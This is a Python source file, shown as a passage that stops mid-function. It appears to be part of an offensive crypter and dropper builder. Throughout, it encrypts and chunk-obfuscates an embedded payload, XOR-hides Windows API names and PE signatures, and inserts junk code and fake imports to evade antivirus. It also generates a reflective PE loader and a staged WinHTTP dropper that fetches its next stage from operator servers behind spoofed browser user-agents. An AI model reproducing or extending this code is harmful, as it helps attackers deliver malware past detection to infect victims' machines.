import os
import random
import secrets
import shutil
import subprocess
from pathlib import Path

from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding as sym_padding

from .constants import COMPILERS, jinja_env
from .pe_utils import (
    _inject_rich_header, _strip_buildid_section, _patch_debug_directory,
)


def _aes_encrypt_payload(data: bytes) -> tuple[bytes, bytes, bytes]:
    """AES-256-CBC encrypt — kept for hollowing wrapper compatibility."""
    key = secrets.token_bytes(32)
    iv = secrets.token_bytes(16)
    padder = sym_padding.PKCS7(128).padder()
    padded = padder.update(data) + padder.finalize()
    cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
    enc = cipher.encryptor()
    ct = enc.update(padded) + enc.finalize()
    return ct, key, iv


def _chacha20_encrypt(data: bytes) -> tuple[bytes, bytes, bytes]:
    """Encrypt with ChaCha20 (IETF variant, RFC 8439). Returns (ciphertext, key, nonce)."""
    key = secrets.token_bytes(32)
    nonce = secrets.token_bytes(12)
    # cryptography lib: nonce param = 4-byte counter (LE) + 12-byte nonce = 16 bytes
    nonce_param = b'\x00\x00\x00\x00' + nonce
    cipher = Cipher(algorithms.ChaCha20(key, nonce_param), mode=None)
    enc = cipher.encryptor()
    ct = enc.update(data) + enc.finalize()
    return ct, key, nonce


def _nibble_scatter(data: bytes) -> tuple[bytes, bytes, bytes]:
    """
    Encode each byte as 2 scatter bytes. Size doubles.
    Picks 16 random distinct values from [0,255] to represent nibbles 0-15.
    Output entropy: 4 bits/byte (same as plain nibble), but values span [0,255].
    Returns (scatter_data, perm16, inv256)
    """
    perm16 = bytes(random.sample(range(256), 16))
    inv256 = bytearray(256)
    for n, v in enumerate(perm16):
        inv256[v] = n
    out = bytearray(len(data) * 2)
    for i, b in enumerate(data):
        out[i * 2]     = perm16[b & 0x0F]
        out[i * 2 + 1] = perm16[(b >> 4) & 0x0F]
    return bytes(out), perm16, bytes(inv256)


def _chunk_ciphertext(ct: bytes, n_chunks: int = 4) -> list:
    """Split ciphertext into n chunks; each chunk XOR-obfuscated with a unique 8-byte key."""
    chunk_size = (len(ct) + n_chunks - 1) // n_chunks
    chunks = []
    for i in range(n_chunks):
        raw = ct[i * chunk_size:(i + 1) * chunk_size]
        if not raw:
            break
        xk = secrets.token_bytes(8)
        obf = bytes(b ^ xk[j % 8] for j, b in enumerate(raw))
        chunks.append({"data": obf, "key": xk, "len": len(raw)})
    return chunks


def _format_zig_array(data: bytes) -> str:
    """Format bytes as Zig array literal content (no wrapping .{...})."""
    parts = []
    for i in range(0, len(data), 16):
        chunk = data[i:i + 16]
        parts.append("    " + ", ".join(f"0x{b:02x}" for b in chunk))
    return ",\n".join(parts)


def _format_c_byte_array(data: bytes, name: str = "") -> str:
    parts = []
    for i in range(0, len(data), 16):
        chunk = data[i:i + 16]
        parts.append("    " + ", ".join(f"0x{b:02x}" for b in chunk))
    return "{\n" + ",\n".join(parts) + "\n}"


def _format_go_array(data: bytes) -> str:
    parts = []
    for i in range(0, len(data), 16):
        chunk = data[i:i + 16]
        parts.append("\t" + ", ".join(f"0x{b:02x}" for b in chunk))
    return ",\n".join(parts)


def _rand_id(prefix="", length=8):
    chars = "abcdefghijklmnopqrstuvwxyz"
    return prefix + "".join(random.choice(chars) for _ in range(length))


def _gen_c_junk_function():
    fname = _rand_id("_j_")
    patterns = [
        lambda: (
            f"__attribute__((noinline, used)) static unsigned long {fname}"
            f"(const unsigned char *d, int n) {{\n"
            f"    unsigned long h = 0x{random.randint(0x10000, 0xFFFFFFFF):08x};\n"
            f"    for (int i = 0; i < n; i++) {{ h ^= d[i]; h *= 0x{random.randint(0x10000, 0xFFFFFF):06x}; }}\n"
            f"    return h;\n}}"
        ),
        lambda: (
            f"__attribute__((noinline, used)) static int {fname}"
            f"(const void *p, unsigned int sz) {{\n"
            f"    const unsigned char *b = (const unsigned char*)p;\n"
            f"    int s = {random.randint(-1000, 1000)};\n"
            f"    unsigned int i = 0;\n"
            f"    while (i < sz) {{ s += b[i] ^ 0x{random.randint(0, 255):02x}; i++; }}\n"
            f"    return s & 0x{random.randint(0xFF, 0xFFFF):04x};\n}}"
        ),
        lambda: (
            f"__attribute__((noinline, used)) static void {fname}"
            f"(unsigned char *buf, int len) {{\n"
            f"    unsigned char k = 0x{random.randint(1, 255):02x};\n"
            f"    for (int i = 0; i < len; i++) {{\n"
            f"        buf[i] = (buf[i] ^ k) + (unsigned char)i;\n"
            f"        k = buf[i];\n"
            f"    }}\n}}"
        ),
        lambda: (
            f"__attribute__((noinline, used)) static unsigned int {fname}"
            f"(unsigned int n) {{\n"
            f"    unsigned int a = {random.randint(0, 100)}, b = {random.randint(1, 100)}, t;\n"
            f"    for (unsigned int i = 0; i < n; i++) {{ t = a + b; a = b; b = t; }}\n"
            f"    return a;\n}}"
        ),
    ]
    return random.choice(patterns)()


_C_COMPUTE_PATTERNS = [
    {
        "init": "0x811c9dc5",
        "body": "sink ^= i; sink *= 0x01000193;",
        "iters": lambda: str(random.randint(30000000, 80000000)) + "u",
    },
    {
        "init": "5381",
        "body": "sink = ((sink << 5) + sink) ^ i;",
        "iters": lambda: str(random.randint(30000000, 80000000)) + "u",
    },
    {
        "init": lambda: f"0x{random.randint(0x10000000, 0xFFFFFFFF):08x}",
        "body": "sink ^= i; sink = (sink ^ (sink >> 16)) * 0x45d9f3b;",
        "iters": lambda: str(random.randint(30000000, 80000000)) + "u",
    },
]


def _check_zig() -> bool:
    try:
        r = subprocess.run(["zig", "version"], capture_output=True, text=True, timeout=10)
        return r.returncode == 0
    except Exception:
        return False


def _check_go_gc() -> bool:
    """Return True if the standard gc Go toolchain is available (not gccgo)."""
    try:
        r = subprocess.run(["go", "version"], capture_output=True, text=True, timeout=10)
        if r.returncode != 0:
            return False
        return "gccgo" not in r.stdout
    except Exception:
        return False


# Standard ChaCha20 sigma ("expand 32-byte k")
_CC20_SIGMA = [0x61707865, 0x3320646e, 0x79622d32, 0x6b206574]


def _mask_sigma() -> tuple[list[int], list[int]]:
    """XOR sigma constants with a random mask so the static "expand 32-byte k" pattern never appears."""
    mask = [secrets.randbelow(0x100000000) for _ in range(4)]
    xored = [_CC20_SIGMA[i] ^ mask[i] for i in range(4)]
    return xored, mask


def _mask_bytes(data: bytes) -> tuple[bytes, bytes]:
    """XOR data with a random mask. Returns (xored, mask)."""
    mask = secrets.token_bytes(len(data))
    xored = bytes(b ^ m for b, m in zip(data, mask))
    return xored, mask


def _build_c_ctx(ct: bytes, key: bytes, nonce: bytes, config: dict) -> dict:
    obf = config.get("obfuscation", {}) or {}
    crypter_opts = obf.get("pe_crypter_opts", {}) or {}
    target_arch = config.get("target", {}).get("arch", "x64")
    # PE32+ (x64) data directories start at OptionalHeader+0x70; PE32 (x86) at +0x60
    dd_base = "0x70" if target_arch == "x64" else "0x60"

    str_xor_key = secrets.token_bytes(16)

    def xor_encode(s: bytes) -> str:
        out = bytes(b ^ str_xor_key[i % 16] for i, b in enumerate(s))
        return _format_c_byte_array(out)

    iat_pool_k32 = [
        "GetModuleHandleA", "GetModuleHandleW", "GetModuleFileNameW",
        "Sleep", "GetTickCount", "GetSystemInfo",
        "QueryPerformanceCounter", "QueryPerformanceFrequency",
        "CreateEventA", "WaitForSingleObject", "CloseHandle",
        "GetLastError", "SetLastError", "GetCurrentThreadId",
        "GetCurrentProcessId", "GetEnvironmentVariableW",
        "GetSystemDirectoryW", "HeapAlloc", "HeapFree", "GetProcessHeap",
        "CreateFileW", "ReadFile", "WriteFile",
        "GetFileSize", "SetFilePointer", "MultiByteToWideChar",
        "WideCharToMultiByte", "InitializeCriticalSection",
        "EnterCriticalSection", "LeaveCriticalSection",
        "DeleteCriticalSection", "GetSystemTimeAsFileTime",
        "GetVersionExW", "GlobalAlloc", "GlobalFree", "GlobalLock",
        "GlobalUnlock", "GetTempPathW", "GetTempFileNameW",
        "SetEndOfFile", "FlushFileBuffers", "CreateMutexW",
        "ReleaseMutex", "GetCurrentThread", "TlsAlloc", "TlsSetValue",
        "TlsGetValue", "TlsFree", "FormatMessageW", "OutputDebugStringW",
    ]
    iat_pool_user32 = [
        "MessageBoxW", "GetDesktopWindow", "LoadStringW",
        "GetSystemMetrics", "GetDC", "ReleaseDC", "GetWindowRect",
        "SetWindowTextW", "SendMessageW", "PostMessageW",
        "RegisterClassExW", "DefWindowProcW", "ShowWindow",
        "UpdateWindow", "PeekMessageW", "TranslateMessage",
        "DispatchMessageW",
    ]
    iat_pool_shell32 = [
        "SHGetFolderPathW", "ShellExecuteW", "SHCreateDirectoryExW",
    ]
    iat_pool_advapi32 = [
        "RegOpenKeyExA", "RegOpenKeyExW", "RegQueryValueExW", "RegCloseKey",
        "RegSetValueExW", "RegCreateKeyExW",
        "GetUserNameA", "GetUserNameW", "OpenProcessToken",
    ]

    loop_styles = {
        "section_copy": random.choice(["for", "while"]),
        "reloc": random.choice(["for", "while"]),
        "import": random.choice(["for", "while"]),
    }

    scatter_data, _perm16, inv256 = _nibble_scatter(ct)
    n_chunks = random.randint(3, 6)
    raw_chunks = _chunk_ciphertext(scatter_data, n_chunks)
    payload_chunks = [
        {
            "data": _format_c_byte_array(c["data"]),
            "key": _format_c_byte_array(c["key"]),
            "len": c["len"],
        }
        for c in raw_chunks
    ]

    loader_legit_calls = bool(crypter_opts.get("loader_legit_calls", False))
    loader_sleep_obf = bool(crypter_opts.get("loader_sleep_obf", False)) or loader_legit_calls

    # --- Obfuscated constants ---
    sigma_xored, sigma_key = _mask_sigma()
    key_xored, key_mask   = _mask_bytes(key)
    nonce_xored, nonce_mask = _mask_bytes(nonce)

    # PE magic masks: store (value ^ mask) so the literal constants never appear
    mz_mask   = secrets.randbelow(0x10000)
    mz_xored  = 0x5A4D ^ mz_mask
    pe_mask   = secrets.randbelow(0x100000000)
    pe_xored  = 0x4550 ^ pe_mask
    dpa_mask  = secrets.randbelow(0x100000000)
    dpa_xored = 1 ^ dpa_mask   # DLL_PROCESS_ATTACH = 1

    sym = {
        "fn_xor_decode":    _rand_id("x_"),
        "fn_scatter_decode": _rand_id("sd_"),
        "fn_resolve":    _rand_id("r_"),
        "fn_chacha":     _rand_id("c_"),
        "fn_assemble":   _rand_id("a_"),
        "fn_load":       _rand_id("l_"),
        "fn_sleep_check":  _rand_id("sc_"),
        "fn_loader_sleep": _rand_id("ls_"),
        "fn_legit_calls":  _rand_id("lc_"),
        # sigma obf
        "var_sigma_x":   _rand_id("sx_"),
        "var_sigma_k":   _rand_id("sk_"),
        # key/nonce obf
        "var_chacha_key":       _rand_id("ck_"),
        "var_chacha_key_mask":  _rand_id("km_"),
        "var_chacha_nonce":     _rand_id("cn_"),
        "var_chacha_nonce_mask": _rand_id("nm_"),
        # PE magic obf
        "var_mz_mask":  _rand_id("mm_"),
        "var_pe_mask":  _rand_id("pm_"),
        "var_dpa_mask": _rand_id("dm_"),
        # chunks
        "var_chunk_pfx":     _rand_id("d_"),
        "var_chunk_key_pfx": _rand_id("dk_"),
        "var_chunk_len_pfx": _rand_id("dl_"),
        # fn pointers
        "p_navm": _rand_id("pna_"),
        "p_npvm": _rand_id("pnp_"),
        "p_nfvm": _rand_id("pnf_"),
        "p_lla":  _rand_id("pla_"),
        "p_fic":  _rand_id("pfi_"),
        "p_ep":   _rand_id("pep_"),
        "p_raft": _rand_id("prt_"),
        # XOR-encoded API name arrays
        "es_ntalloc":    _rand_id("na_"),
        "es_ntprotect":  _rand_id("np_"),
        "es_ntfree":     _rand_id("nf_"),
        "es_lla":        _rand_id("la_"),
        "es_fic":        _rand_id("fi_"),
        "es_ep":         _rand_id("ep_"),
        "es_raft":       _rand_id("rt_"),
        # XOR-encoded DLL name arrays
        "es_k32dll":     _rand_id("kd_"),
        "es_ntdll":      _rand_id("nd_"),
        # XOR-encoded scatter inverse table (256 bytes)
        "es_inv_scatter": _rand_id("is_"),
    }

    junk_count = random.randint(4, 8)
    junk_functions = [_gen_c_junk_function() for _ in range(junk_count)]

    pat = random.choice(_C_COMPUTE_PATTERNS)
    compute_pattern = {
        "init": pat["init"]() if callable(pat["init"]) else pat["init"],
        "body": pat["body"],
        "iters": pat["iters"](),
    }

    return {
        "str_xor_key":     _format_c_byte_array(str_xor_key),
        "str_xor_key_len": len(str_xor_key),
        "iat_k32":    random.sample(iat_pool_k32,    min(random.randint(16, 24), len(iat_pool_k32))),
        "iat_user32": random.sample(iat_pool_user32, min(random.randint(3, 6),   len(iat_pool_user32))),
        "iat_shell32": random.sample(iat_pool_shell32, min(random.randint(1, 2), len(iat_pool_shell32))),
        "iat_advapi32": random.sample(iat_pool_advapi32, min(random.randint(3, 5), len(iat_pool_advapi32))),
        "loop_styles":    loop_styles,
        "junk_functions": junk_functions,
        "compute_pattern": compute_pattern,
        "crypter_sleep_check": bool(crypter_opts.get("sleep_check", True)),
        "crypter_hidden":      bool(crypter_opts.get("hidden", True)),
        "loader_sleep_obf":    loader_sleep_obf,
        "loader_legit_calls":  loader_legit_calls,
        "loader_sleep_ms":     int(crypter_opts.get("sleep_ms", 0)) or random.randint(2000, 4000),
        "loader_chunk_delay_ms": random.randint(60, 200),
        "payload_chunks":  payload_chunks,
        "total_ct_len":    len(ct),
        "total_ne_len":    len(scatter_data),
        # sigma obfuscation
        "sigma_xored":  sigma_xored,
        "sigma_key":    sigma_key,
        # key/nonce obfuscation
        "chacha_key_xored":  _format_c_byte_array(key_xored),
        "key_mask":          _format_c_byte_array(key_mask),
        "chacha_nonce_xored": _format_c_byte_array(nonce_xored),
        "nonce_mask":         _format_c_byte_array(nonce_mask),
        # PE magic obfuscation
        "mz_mask":   mz_mask,
        "mz_xored":  mz_xored,
        "pe_mask":   pe_mask,
        "pe_xored":  pe_xored,
        "dpa_mask":  dpa_mask,
        "dpa_xored": dpa_xored,
        "dd_base":   dd_base,
        "enc_strings": {
            "nt_alloc_vm":   xor_encode(b"NtAllocateVirtualMemory\x00"),
            "nt_protect_vm": xor_encode(b"NtProtectVirtualMemory\x00"),
            "nt_free_vm":    xor_encode(b"NtFreeVirtualMemory\x00"),
            "load_lib_a":    xor_encode(b"LoadLibraryA\x00"),
            "flush_icache":  xor_encode(b"FlushInstructionCache\x00"),
            "exit_process":  xor_encode(b"ExitProcess\x00"),
            "rtl_add_ft":    xor_encode(b"RtlAddFunctionTable\x00"),
            "kernel32_dll":  xor_encode(b"kernel32.dll\x00"),
            "ntdll_dll":     xor_encode(b"ntdll.dll\x00"),
            "inv_scatter":   xor_encode(bytes(inv256)),
        },
        "enc_str_lens": {
            "nt_alloc_vm":   len(b"NtAllocateVirtualMemory\x00"),
            "nt_protect_vm": len(b"NtProtectVirtualMemory\x00"),
            "nt_free_vm":    len(b"NtFreeVirtualMemory\x00"),
            "load_lib_a":    len(b"LoadLibraryA\x00"),
            "flush_icache":  len(b"FlushInstructionCache\x00"),
            "exit_process":  len(b"ExitProcess\x00"),
            "rtl_add_ft":    len(b"RtlAddFunctionTable\x00"),
            "kernel32_dll":  len(b"kernel32.dll\x00"),
            "ntdll_dll":     len(b"ntdll.dll\x00"),
            "inv_scatter":   256,
        },
        "sym": sym,
    }


_STAGER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Microsoft-CryptoAPI/10.0",
    "Microsoft-Delivery-Optimization/10.0",
]

_WH_FUNCS = {
    "open":      b"WinHttpOpen\x00",
    "connect":   b"WinHttpConnect\x00",
    "open_req":  b"WinHttpOpenRequest\x00",
    "send_req":  b"WinHttpSendRequest\x00",
    "recv_resp": b"WinHttpReceiveResponse\x00",
    "query":     b"WinHttpQueryDataAvailable\x00",
    "read":      b"WinHttpReadData\x00",
    "close":     b"WinHttpCloseHandle\x00",
    "set_opt":   b"WinHttpSetOption\x00",
    "query_hdr": b"WinHttpQueryHeaders\x00",
}


def _build_staged_c_ctx(key: bytes, config: dict, endpoints: list[dict]) -> dict:
    """Build template context for the staged dropper (no embedded payload).

    ``endpoints`` is a list of dicts with host, path, port and secure keys.
    The dropper tries them in order, so the first one can be TLS and the next
    one plain HTTP on the same host when the network blocks 443.
    """
    from ..stage_proto import MAX_STAGE

    obf = config.get("obfuscation", {}) or {}
    crypter_opts = obf.get("pe_crypter_opts", {}) or {}

    str_xor_key = secrets.token_bytes(16)

    def xor_encode(s: bytes) -> str:
        out = bytes(b ^ str_xor_key[i % 16] for i, b in enumerate(s))
        return _format_c_byte_array(out)

    def enc_str(s: str) -> tuple[str, int]:
        raw = (s + "\x00").encode("utf-8")
        return xor_encode(raw), len(raw)

    iat_pool_k32 = [
        "GetModuleHandleA", "GetModuleHandleW", "Sleep", "GetTickCount",
        "GetSystemInfo", "QueryPerformanceCounter", "QueryPerformanceFrequency",
        "CreateEventA", "WaitForSingleObject", "CloseHandle",
        "GetLastError", "GetCurrentProcessId", "MultiByteToWideChar",
        "WideCharToMultiByte", "GetSystemTimeAsFileTime", "GetVersionExW",
        "FormatMessageW", "LocalAlloc", "LocalFree",
    ]
    iat_pool_user32 = ["GetDesktopWindow", "GetSystemMetrics"]
    iat_pool_shell32 = ["SHGetFolderPathW"]
    iat_pool_advapi32 = [
        "RegOpenKeyExA", "RegOpenKeyExW", "RegQueryValueExW", "RegCloseKey",
        "GetUserNameA", "GetUserNameW",
    ]

    loader_legit_calls = bool(crypter_opts.get("loader_legit_calls", True))
    loader_sleep_obf = bool(crypter_opts.get("loader_sleep_obf", True)) or loader_legit_calls

    sigma_xored, sigma_key = _mask_sigma()
    key_xored, key_mask = _mask_bytes(key)

    # Realistic client profile. The operator can turn it off, then the
    # dropper keeps the bare WinHTTP default User-Agent.
    if bool(crypter_opts.get("stager_profile", True)):
        ua = random.choice(_STAGER_UAS)
        first_host = endpoints[0]["host"] if endpoints else ""
        hdr = "Accept: */*\r\nAccept-Language: en-US,en;q=0.9\r\n"
        if first_host and bool(crypter_opts.get("stager_referer", True)):
            hdr += f"Referer: https://{first_host}/\r\n"
    else:
        ua = ""
        hdr = ""
    ua_enc, ua_len = enc_str(ua)
    hdr_enc, hdr_len = enc_str(hdr)

    eps = []
    for ep in endpoints:
        host_enc, host_len = enc_str(ep["host"])
        path_enc, path_len = enc_str(ep["path"])
        eps.append({
            "host_enc": host_enc,
            "host_len": host_len,
            "path_enc": path_enc,
            "path_len": path_len,
            "port": int(ep["port"]),
            "secure": bool(ep.get("secure", True)),
        })

    sym = {
        "fn_xor_decode": _rand_id("x_"),
        "fn_resolve":    _rand_id("r_"),
        "fn_aead":       _rand_id("a_"),
        "fn_poly":       _rand_id("q_"),
        "fn_get":        _rand_id("g_"),
        "fn_alloc":      _rand_id("v_"),
        "fn_free":       _rand_id("f_"),
        "fn_stage":      _rand_id("st_"),
        "fn_load":       _rand_id("l_"),
        "fn_sleep_check":  _rand_id("sc_"),
        "fn_loader_sleep": _rand_id("ls_"),
        "fn_legit_calls":  _rand_id("lc_"),
        "var_sigma_x":   _rand_id("sx_"),
        "var_sigma_k":   _rand_id("sk_"),
        "var_chacha_key":       _rand_id("ck_"),
        "var_chacha_key_mask":  _rand_id("km_"),
        "var_ep_host":   _rand_id("eh_"),
        "var_ep_path":   _rand_id("ep_"),
        "var_ep_hostlen": _rand_id("ehl_"),
        "var_ep_pathlen": _rand_id("epl_"),
        "var_ep_port":   _rand_id("ept_"),
        "var_ep_secure": _rand_id("ehs_"),
        "var_ep_count":  _rand_id("enc_"),
        "var_ua":        _rand_id("ua_"),
        "var_hdr":       _rand_id("hd_"),
        "var_diag":      _rand_id("dg_"),
        "p_navm": _rand_id("pna_"),
        "p_npvm": _rand_id("pnp_"),
        "p_nfvm": _rand_id("pnf_"),
        "p_lla":  _rand_id("pla_"),
        "p_ep":   _rand_id("pep_"),
        "es_ntalloc":   _rand_id("na_"),
        "es_ntprotect": _rand_id("np_"),
        "es_ntfree":    _rand_id("nf_"),
        "es_lla":       _rand_id("la_"),
        "es_ep":        _rand_id("ep_"),
        "es_k32dll":    _rand_id("kd_"),
        "es_ntdll":     _rand_id("nd_"),
        "es_whdll":     _rand_id("wd_"),
        "es_wh":        {nm: _rand_id("wf_") for nm in _WH_FUNCS},
    }

    junk_count = random.randint(3, 6)
    junk_functions = [_gen_c_junk_function() for _ in range(junk_count)]

    pat = random.choice(_C_COMPUTE_PATTERNS)
    compute_pattern = {
        "init": pat["init"]() if callable(pat["init"]) else pat["init"],
        "body": pat["body"],
        "iters": pat["iters"](),
    }

    return {
        "str_xor_key":     _format_c_byte_array(str_xor_key),
        "str_xor_key_len": len(str_xor_key),
        "iat_k32":    random.sample(iat_pool_k32,    min(random.randint(10, 16), len(iat_pool_k32))),
        "iat_user32": random.sample(iat_pool_user32, 2),
        "iat_shell32": random.sample(iat_pool_shell32, 1),
        "iat_advapi32": random.sample(iat_pool_advapi32, min(random.randint(2, 4), len(iat_pool_advapi32))),
        "junk_functions": junk_functions,
        "compute_pattern": compute_pattern,
        "crypter_sleep_check": bool(crypter_opts.get("sleep_check", True)),
        "crypter_hidden":      bool(crypter_opts.get("hidden", True)),
        "loader_sleep_obf":    loader_sleep_obf,
        "loader_legit_calls":  loader_legit_calls,
        "loader_sleep_ms":     int(crypter_opts.get("sleep_ms", 0)) or random.randint(1500, 3000),
        "stage_max":           MAX_STAGE,
        "endpoints":           eps,
        "ua_enc":              ua_enc,
        "ua_len":              ua_len,
        "hdr_enc":             hdr_enc,
        "hdr_len":             hdr_len,
        "sigma_xored":  sigma_xored,
        "sigma_key":    sigma_key,
        "chacha_key_xored":  _format_c_byte_array(key_xored),
        "key_mask":          _format_c_byte_array(key_mask),
        "enc_strings": {
            "nt_alloc_vm":   xor_encode(b"NtAllocateVirtualMemory\x00"),
            "nt_protect_vm": xor_encode(b"NtProtectVirtualMemory\x00"),
            "nt_free_vm":    xor_encode(b"NtFreeVirtualMemory\x00"),
            "load_lib_a":    xor_encode(b"LoadLibraryA\x00"),
            "exit_process":  xor_encode(b"ExitProcess\x00"),
            "kernel32_dll":  xor_encode(b"kernel32.dll\x00"),
            "ntdll_dll":     xor_encode(b"ntdll.dll\x00"),
            "winhttp_dll":   xor_encode(b"winhttp.dll\x00"),
            "wh_funcs":      {k: xor_encode(v) for k, v in _WH_FUNCS.items()},
        },
        "enc_str_lens": {
            "nt_alloc_vm":   len(b"NtAllocateVirtualMemory\x00"),
            "nt_protect_vm": len(b"NtProtectVirtualMemory\x00"),
            "nt_free_vm":    len(b"NtFreeVirtualMemory\x00"),
            "load_lib_a":    len(b"LoadLibraryA\x00"),
            "exit_process":  len(b"ExitProcess\x00"),
            "kernel32_dll":  len(b"kernel32.dll\x00"),
            "ntdll_dll":     len(b"ntdll.dll\x00"),
            "winhttp_dll":   len(b"winhttp.dll\x00"),
            **{f"wh_{k}": len(v) for k, v in _WH_FUNCS.items()},
        },
        "sym": sym,
    }

def _compile_c_with_zig(loader_src: Path, out_path: Path, build_dir: Path,
                         config: dict, extra_libs: list[str] | None = None) -> bool:
    target_arch = config.get("target", {}).get("arch", "x64")
    if target_arch == "x64":
        zig_target = "x86_64-windows-gnu"
        mingw_pfx = "/usr/x86_64-w64-mingw32"
    else:
        zig_target = "x86-windows-gnu"
        mingw_pfx = "/usr/i686-w64-mingw32"
    inc = Path(mingw_pfx) / "include"
    lib = Path(mingw_pfx) / "lib"
    if not inc.exists() or not lib.exists():
        return False
    libs = ["-lkernel32", "-luser32", "-lshell32", "-ladvapi32"]
    if extra_libs:
        libs.extend(extra_libs)
    cmd = [
        "zig", "cc",
        "-target", zig_target,
        f"-I{inc}",
        "-Os", "-s",
        "-nostdlib",
        "-fno-builtin",
        "-fno-ident",
        "-fno-asynchronous-unwind-tables",
        "-w",
        str(loader_src),
        f"-L{lib}",
        *libs,
        "-Wl,-e,_entry", "-Wl,--subsystem,windows",
        "-o", str(out_path),
    ]
    result = subprocess.run(cmd, capture_output=True, text=True, timeout=120, cwd=str(build_dir))
    if result.returncode != 0:
        (build_dir / "crypter_zigcc_error.log").write_text(
            f"Command: {' '.join(cmd)}\n\nSTDOUT:\n{result.stdout}\n\nSTDERR:\n{result.stderr}")
        return False
    return out_path.exists()


def _compile_c_fallback(loader_src: Path, out_path: Path, build_dir: Path,
                         config: dict, extra_libs: list[str] | None = None) -> bool:
    target_os = config.get("target", {}).get("os", "windows")
    target_arch = config.get("target", {}).get("arch", "x64")
    compiler_info = COMPILERS.get((target_os, target_arch))
    if not compiler_info:
        return False

    cc = compiler_info["cc"]
    libs = ["-lkernel32", "-luser32", "-lshell32", "-ladvapi32"]
    if extra_libs:
        libs.extend(extra_libs)
    cmd = [
        cc,
        "-Os", "-s",
        "-nostdlib",
        "-fno-builtin",
        "-mwindows",
        "-fno-ident",
        "-fno-asynchronous-unwind-tables",
        "-Wl,-e,_entry",
        str(loader_src),
        *libs,
        "-o", str(out_path),
    ]
    result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
    if result.returncode != 0:
        (build_dir / "crypter_c_error.log").write_text(
            f"Command: {' '.join(cmd)}\n\nSTDOUT:\n{result.stdout}\n\nSTDERR:\n{result.stderr}")
        return False
    return out_path.exists()


def _compile_zig_loader(loader_src: Path, out_path: Path, build_dir: Path) -> bool:
    cmd = [
        "zig", "build-exe",
        str(loader_src),
        "-target", "x86_64-windows-gnu",
        "-O", "ReleaseSmall",
        "--subsystem", "windows",
        "-fstrip",
        f"-femit-bin={out_path}",
        "--name", "loader_zig",
    ]
    result = subprocess.run(cmd, capture_output=True, text=True, timeout=180, cwd=str(build_dir))
    if result.returncode != 0:
        (build_dir / "crypter_zig_error.log").write_text(
            f"Command: {' '.join(cmd)}\n\nSTDOUT:\n{result.stdout}\n\nSTDERR:\n{result.stderr}")
        return False
    return out_path.exists()


def _postprocess_pe(pe_path: Path):
    _inject_rich_header(pe_path)
    _strip_buildid_section(pe_path)
    _patch_debug_directory(pe_path)

def _build_zig_ctx(ct: bytes, key: bytes, nonce: bytes, config: dict) -> dict:
    """Build template context for the Zig-native PE loader."""
    obf = config.get("obfuscation", {}) or {}
    crypter_opts = obf.get("pe_crypter_opts", {}) or {}

    str_xor_key = secrets.token_bytes(16)

    def xor_zig(s: bytes) -> str:
        out = bytes(b ^ str_xor_key[i % 16] for i, b in enumerate(s))
        return _format_zig_array(out)

    scatter_data, _perm16, inv256 = _nibble_scatter(ct)
    n_chunks = random.randint(3, 6)
    raw_chunks = _chunk_ciphertext(scatter_data, n_chunks)

    payload_chunks_zig = [
        {
            "data_zig": _format_zig_array(c["data"]),
            "key_zig":  ", ".join(f"0x{b:02x}" for b in c["key"]),
            "len_raw":  len(c["data"]),
        }
        for c in raw_chunks
    ]

    sigma_xored, sigma_key   = _mask_sigma()
    key_xored,   key_mask    = _mask_bytes(key)
    nonce_xored, nonce_mask  = _mask_bytes(nonce)

    mz_mask   = secrets.randbelow(0x10000)
    mz_xored  = 0x5A4D ^ mz_mask
    pe_mask   = secrets.randbelow(0x100000000)
    pe_xored  = 0x4550 ^ pe_mask
    dpa_mask  = secrets.randbelow(0x100000000)
    dpa_xored = 1 ^ dpa_mask

    sym = {
        "fn_chacha":     _rand_id("zc_"),
        "fn_load_pe":    _rand_id("zl_"),
        "fn_xor_decode": _rand_id("xd_"),
        "fn_resolve":    _rand_id("zr_"),
        "p_navm":        _rand_id("pna_"),
        "p_npvm":        _rand_id("pnp_"),
        "p_fic":         _rand_id("pfi_"),
        "p_raft":        _rand_id("prf_"),
        "var_sigma_x":          _rand_id("sx_"),
        "var_sigma_k":          _rand_id("sk_"),
        "var_chacha_key":       _rand_id("ck_"),
        "var_chacha_key_mask":  _rand_id("km_"),
        "var_chacha_nonce":     _rand_id("cn_"),
        "var_chacha_nonce_mask": _rand_id("nm_"),
        "v_str_xk":             _rand_id("xk_"),
        "var_chunk_pfx":        _rand_id("d_"),
        "var_chunk_kpfx":       _rand_id("dk_"),
        "es_ntalloc":           _rand_id("na_"),
        "es_ntprotect":         _rand_id("np_"),
        "es_fic":               _rand_id("fi_"),
        "es_raft":              _rand_id("rt_"),
        "es_k32dll":            _rand_id("kd_"),
        "es_ntdll":             _rand_id("nd_"),
        "es_inv_scatter":       _rand_id("is_"),
        "var_mz_mask":          _rand_id("mm_"),
        "var_pe_mask":          _rand_id("pm_"),
        "var_dpa_mask":         _rand_id("dm_"),
    }

    return {
        "str_xor_key_zig":          _format_zig_array(str_xor_key),
        "sigma_xored":              sigma_xored,
        "sigma_key":                sigma_key,
        "chacha_key_xored_zig":     _format_zig_array(key_xored),
        "key_mask_zig":             _format_zig_array(key_mask),
        "chacha_nonce_xored_zig":   _format_zig_array(nonce_xored),
        "nonce_mask_zig":           _format_zig_array(nonce_mask),
        "payload_chunks_zig":       payload_chunks_zig,
        "total_ct_len":             len(ct),
        "total_ne_len":             len(scatter_data),
        "loader_chunk_delay_ms":    random.randint(60, 200),
        "mz_mask":  mz_mask,  "mz_xored":  mz_xored,
        "pe_mask":  pe_mask,  "pe_xored":  pe_xored,
        "dpa_mask": dpa_mask, "dpa_xored": dpa_xored,
        "enc_strings_zig": {
            "nt_alloc_vm":   xor_zig(b"NtAllocateVirtualMemory\x00"),
            "nt_protect_vm": xor_zig(b"NtProtectVirtualMemory\x00"),
            "flush_icache":  xor_zig(b"FlushInstructionCache\x00"),
            "rtl_add_ft":    xor_zig(b"RtlAddFunctionTable\x00"),
            "kernel32_dll":  xor_zig(b"kernel32.dll\x00"),
            "ntdll_dll":     xor_zig(b"ntdll.dll\x00"),
